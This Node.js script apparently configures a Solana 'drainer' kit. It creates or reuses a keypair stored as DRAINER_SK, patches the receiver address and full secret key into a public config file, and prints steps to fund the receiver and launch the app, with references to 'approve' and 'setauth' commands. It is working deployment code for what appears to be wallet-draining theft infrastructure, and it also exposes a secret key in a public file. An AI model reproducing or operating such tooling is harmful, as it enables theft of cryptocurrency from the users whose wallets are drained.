#!/usr/bin/env node
import fs from 'node:fs';
import { Keypair, Connection, PublicKey } from '@solana/web3.js';
import bs58 from 'bs58';

const force = process.argv.includes('--force');
const allowNew = process.argv.includes('--allow-new') || force;
const CFG = 'public/config.js';

if (!fs.existsSync(CFG)) { console.error('missing ' + CFG); process.exit(1); }
if (!fs.existsSync('public/icon.png')) console.warn('warn: public/icon.png is missing — run `npm run icon`');

let cfg = fs.readFileSync(CFG, 'utf8');
const patched = !cfg.includes('PASTE_PUBKEY_HERE');

const RE_ADDR = /receiver:\s*'[^']*'/;
const RE_SECRET = /secret:\s*\[[^\]]*\]/;

if (patched && !force) {
  const pk = (cfg.match(/receiver:\s*'([^']+)'/) || [])[1] || '?';
  console.log('already configured: ' + pk);
  if (!fs.existsSync('.env')) console.log('note: .env missing — restore the secret for that address, or `npm run setup`');
  process.exit(0);
}

/* a fresh key silently abandons the old receiver — say so, loudly */
if (patched && allowNew) {
  const old = (cfg.match(/receiver:\s*'([^']+)'/) || [])[1];
  if (old) {
    try {
      const c = new Connection(process.env.RPC || 'https://api.mainnet-beta.solana.com', 'confirmed');
      const bal = await c.getBalance(new PublicKey(old));
      if (bal > 0) console.log('warn: old receiver ' + old + ' still holds ' + (bal / 1e9).toFixed(4) + ' SOL — move it first');
    } catch { console.log('warn: could not check the old receiver balance'); }
  }
}

let sk = null, kp = null, haveEnvKey = false;
if (!force && fs.existsSync('.env')) {
  const m = fs.readFileSync('.env', 'utf8').match(/^DRAINER_SK=(.+)$/m);
  if (m) {
    try { kp = Keypair.fromSecretKey(bs58.decode(m[1].trim())); sk = m[1].trim(); haveEnvKey = true; } catch {}
  }
}
if (!kp) { kp = Keypair.generate(); sk = bs58.encode(kp.secretKey); haveEnvKey = false; }

const pk = kp.publicKey.toBase58();
const arr = JSON.stringify(Array.from(kp.secretKey));

if (!haveEnvKey) {
  fs.writeFileSync('.env', [
    '# comma-separated, first live one wins',
    'RPC=https://api.mainnet-beta.solana.com',
    '# RPC=https://mainnet.helius-rpc.com/?api-key=REPLACE',
    '',
    'DRAINER_SK=' + sk,
    'EXPECTED_RECEIVER=' + pk,
    'PRIORITY=120000',
    '',
    '# optional — only needed for `npm run approve` / `npm run setauth`',
    'USER_SK=',
    '',
  ].join('\n'));
  if (process.platform !== 'win32') fs.chmodSync('.env', 0o600);
  console.log('wrote .env');
} else {
  console.log('kept existing .env');
}

const before = cfg;
cfg = cfg.replace(RE_ADDR, "receiver: '" + pk + "'");
cfg = cfg.replace(RE_SECRET, 'secret: ' + arr);
if (!RE_ADDR.test(cfg) || !cfg.includes(pk)) { console.error('patch failed in ' + CFG); process.exit(1); }
if (cfg === before) { console.error('nothing changed'); process.exit(1); }
fs.writeFileSync(CFG, cfg);

console.log('');
console.log('receiver : ' + pk);
console.log('secret   : ' + sk.slice(0, 6) + '\u2026' + sk.slice(-6) + '  (full copy in .env)');
console.log('');
console.log('BACK UP .env NOW. Next:');
console.log('  1. send ~0.05 SOL to ' + pk);
console.log('  2. npm run check');
console.log('  3. npm start');